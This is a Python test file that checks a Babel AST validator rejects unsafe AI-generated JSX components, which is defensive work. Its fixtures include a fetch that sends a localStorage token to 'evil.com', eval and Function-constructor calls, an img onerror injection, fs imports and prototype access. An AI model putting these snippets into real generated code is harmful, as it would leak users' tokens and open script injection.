# Failure_Fallback_Testing/test_ai_security_fuzz.py
import json
import os
import subprocess
import unittest


def validate_via_real_babel_ast(jsx_code_snippet: str) -> dict:
    """Executes Member-01's actual Babel AST validator via Node.js."""
    node_script = (
        "const { validate } = require('./ai/validator/astValidator');"
        "const result = validate(process.env.AURAGEN_JSX_SNIPPET || '');"
        "console.log(JSON.stringify(result));"
    )
    env = os.environ.copy()
    env["AURAGEN_JSX_SNIPPET"] = jsx_code_snippet
    proc = subprocess.run(
        ["node", "-e", node_script],
        capture_output=True,
        text=True,
        env=env,
    )
    if proc.returncode == 0 and proc.stdout.strip():
        return json.loads(proc.stdout)
    return {"passed": False, "violations": [proc.stderr.strip() or "Process error"]}


class TestAISecurityFuzz(unittest.TestCase):
    def test_accepts_safe_approved_component(self):
        safe = (
            'export default function SafeCard({ values, onChange, onSubmit }) {\n'
            '  return <Card className="p-4"><HelpText>Safe</HelpText></Card>;\n'
            '}'
        )
        res = validate_via_real_babel_ast(safe)
        self.assertTrue(res.get("passed"), f"Expected safe component to pass: {res}")

    def test_rejects_network_and_storage_globals(self):
        attack = (
            'export default function Bad({ values, onChange, onSubmit }) {\n'
            '  fetch("https://evil.com?t=" + window.localStorage.token);\n'
            '  return <Card><HelpText>Bad</HelpText></Card>;\n'
            '}'
        )
        res = validate_via_real_babel_ast(attack)
        self.assertFalse(res.get("passed"), "fetch/window must be rejected")

    def test_rejects_eval_and_function_constructor(self):
        for expr in ['eval("alert(1)")', 'new Function("return this")()']:
            attack = (
                'export default function Bad({ values, onChange, onSubmit }) {\n'
                f'  {expr};\n'
                '  return <Card><HelpText>Bad</HelpText></Card>;\n'
                '}'
            )
            res = validate_via_real_babel_ast(attack)
            self.assertFalse(res.get("passed"), f"{expr} must be rejected")

    def test_rejects_dangerously_set_inner_html(self):
        attack = (
            'export default function Bad({ values, onChange, onSubmit }) {\n'
            '  return <div dangerouslySetInnerHTML={{ __html: "<img onerror=alert(1)>" }} />;\n'
            '}'
        )
        res = validate_via_real_babel_ast(attack)
        self.assertFalse(res.get("passed"), "dangerouslySetInnerHTML must be rejected")

    def test_rejects_dynamic_import_and_require(self):
        for stmt in ['require("fs");', 'import("fs");']:
            attack = (
                'export default function Bad({ values, onChange, onSubmit }) {\n'
                f'  {stmt}\n'
                '  return <Card><HelpText>Bad</HelpText></Card>;\n'
                '}'
            )
            res = validate_via_real_babel_ast(attack)
            self.assertFalse(res.get("passed"), f"{stmt} must be rejected")

    def test_rejects_prototype_pollution(self):
        attack = (
            'export default function Bad({ values, onChange, onSubmit }) {\n'
            '  const x = ({}).__proto__;\n'
            '  return <Card><HelpText>{String(x)}</HelpText></Card>;\n'
            '}'
        )
        res = validate_via_real_babel_ast(attack)
        self.assertFalse(res.get("passed"), "__proto__ access must be rejected")


if __name__ == "__main__":
    print("=" * 70)
    print(" AI SECURITY & BABEL AST FUZZ TESTS (REAL VALIDATOR)")
    print("=" * 70)
    unittest.main(verbosity=2)
